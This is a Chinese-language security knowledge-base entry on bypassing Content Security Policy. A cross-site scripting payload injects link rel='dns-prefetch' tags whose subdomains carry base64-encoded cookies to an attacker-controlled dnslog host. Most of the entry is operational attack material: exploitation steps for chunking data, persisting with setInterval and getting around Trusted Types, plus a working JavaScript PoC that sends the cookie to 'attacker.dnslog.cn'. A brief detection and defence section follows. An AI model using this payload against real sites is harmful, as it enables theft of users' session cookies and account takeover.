---
id: web-generic-xss-dns-prefetch-csp-cookie-dns-exfil
title: CSP 下用 dns-prefetch 把 Cookie 编码进子域经 DNS 外带：不触发 connect-src/img-src 的预解析通道
type: scenario
domain: web
path: web/generic/xss
technique: dns-prefetch-csp-bypass-cookie-dns-exfil
tags:
- xss
- csp
- dns-prefetch
- dns-exfiltration
- cookie
- bypass
- dnslog
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1265
  verified_at: '2026-12-14T18:52:16+08:00'
  notes: 已对照原文核对：dns-prefetch 资源提示绕过 CSP、btoa(document.cookie.split(/;|=/)[1]) 编码进子域、dnslog 收到 base64 子域查询均与原文一致；补充的 DNS 标签长度/字符集约束为通用技术说明；未在浏览器实跑。
url: /docs/web/generic/xss/web-generic-xss-dns-prefetch-csp-cookie-dns-exfil/
draft: false
kb_aliases:
- DNS 预解析外带
- dns-prefetch XSS
- CSP 绕过 DNS 外带
- Cookie DNS 外带
- dnslog 预解析
---

## 一句话结论

在 XSS 受 CSP 限制、无法用 `fetch`/`XMLHttpRequest`/`img` 外带时，向页面注入 `<link rel="dns-prefetch" href="<编码后的数据>.attacker-domain">` 仍会让浏览器对 attacker-domain 发起 DNS 解析；把 Cookie 等数据编码进子域，攻击者用 dnslog/权威 DNS 日志即可还原，形成不受 `connect-src`/`img-src` 约束的 DNS 外带通道。

## 原理

- **dns-prefetch 是资源提示，不是内容加载**：`<link rel="dns-prefetch" href="//host">` 只让浏览器提前解析 host 的 DNS；它不发起 HTTP 请求，也不属于 `fetch`/`connect`/`img` 等被 CSP 指令约束的资源类型，因此 `connect-src`、`img-src`、`script-src` 都拦不住。
- **数据放进子域**：DNS 查询名会被解析器/权威 DNS 记录；把 `document.cookie` 编码后作为子域标签（如 `base64(cookie).attacker.dnslog.cn`），解析请求到达攻击者侧即可读出数据。
- **编码约束**：DNS 标签只允许字母数字和连字符，长度 ≤63，总名 ≤253；`btoa` 产生的 `+`/`/`/`=` 需要换成 base64url 或十六进制，过长时按标签分段多次查询。
- **为什么成立**：CSP 管的是“加载/连接什么”，不管“解析哪个域名”；浏览器的预解析优化把用户可控字符串变成了 DNS 侧信道。文章用 dnslog 收到 `R0ExLjIuMTY0MjI2NDMxNi4xNTMyNTc0NTg3.4q9z30.dnslog.cn`，即 base64 后的 Cookie 值。
- **与其它外带通道的关系**：`img src`、`fetch`、WebSocket 受 CSP 限制；DNS 预解析、`preconnect` 等资源提示提供了旁路；若 DNS 也被过滤/DoH 策略限制，则需换带外通道。

## 触发条件

- 存在 XSS/HTML 注入，且 CSP 阻止了到攻击者域名的 `fetch`/`img`/`script` 等常规外带。
- 能注入 `<link rel="dns-prefetch">`（如通过 `innerHTML`；未启用 Trusted Types 拦截）。
- 攻击者控制可记录 DNS 查询的域名（dnslog/权威 DNS/自建 DNS）。
- 受害者解析器能解析该域名（无 DNS 过滤/黑洞），浏览器未关闭 DNS 预解析。

## 利用步骤

1. 读取数据并编码：`document.cookie`（或 localStorage token），用 base64url/十六进制编码，按 63 字符切分。
2. 注入 `<link rel="dns-prefetch" href="<编码段>.attacker.dnslog.cn">`，可多次追加多个 link 传多段数据。
3. 在 dnslog/权威 DNS 侧观察查询名，按编码逆序还原数据。
4. 若 `innerHTML` 被 Trusted Types 拦截，尝试 `document.head.appendChild(document.createElement('link'))` 等 DOM API（仍受 Trusted Types 对脚本注入的约束，但不一定拦截 link 创建）。
5. 需要持续外带时，用 `setInterval` 反复注入新 link（每次不同子域）。

## PoC

```javascript
// 将第一个 Cookie 值 base64 后作为子域，触发 DNS 预解析
document.querySelector('body').innerHTML +=
  "<link rel='dns-prefetch' href='" +
  window.btoa(document.cookie.split(/;|=/)[1]) +
  ".attacker.dnslog.cn'>";
```

dnslog 侧看到形如 `R0ExLjIuMTY0MjI2NDMxNi4xNTMyNTc0NTg3.attacker.dnslog.cn` 的查询，base64 解码即得 Cookie 值。实际使用时把 `btoa` 输出转为 base64url（替换 `+`→`-`、`/`→`_`、去掉 `=`）以符合 DNS 标签字符集。

## 变体与关联

- 变体：`rel="preconnect"`、`rel="prefetch"`（后者可能受 `default-src` 影响，需实测）；多标签分段；十六进制/自定义字母表编码；用多个域名轮询规避单域限速。
- 关联：[[web-generic-xss-img-attr-injection-localstorage-token-exfil]]（img 属性注入读取 localStorage 外带）；[[ctf-web-noecho-ping-base64-dns-exfil]]（命令执行侧 DNS 外带）；[[pentest-recon-dnslog-log4j-mass-scan]]（dnslog 作为 OOB 观测面）。
- 边界：`X-DNS-Prefetch-Control: off` 或浏览器策略关闭预解析时失效；CSP `require-trusted-types-for 'script'` 可能阻止 `innerHTML` 注入；DNS 过滤/DoH 策略限制外部解析时无回显。

## 检测与防御

- 检测：DNS 日志中出现长随机/Base64 样子域、同一客户端短时间大量不同子域；页面 HTML 中出现 `rel="dns-prefetch"` 指向外部域；CSP 违规报告中的异常资源提示。
- 防御：响应头 `X-DNS-Prefetch-Control: off`；启用 Trusted Types 与严格 CSP 减少 HTML 注入；DNS 层过滤/监控可疑子域；限制浏览器外部 DNS 预解析策略。
